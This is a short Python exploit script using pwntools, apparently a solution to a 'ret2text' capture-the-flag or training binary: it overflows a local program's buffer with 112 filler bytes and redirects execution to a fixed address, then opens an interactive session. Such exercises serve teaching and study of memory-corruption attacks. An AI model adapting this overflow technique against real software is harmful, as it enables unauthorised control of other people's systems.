
from pwn import *

context.arch = 'i386'

p = process('./ret2text')

target = 0x0804863a

payload = b'A' * 112 + p32(target)

p.sendline(payload)
p.interactive()
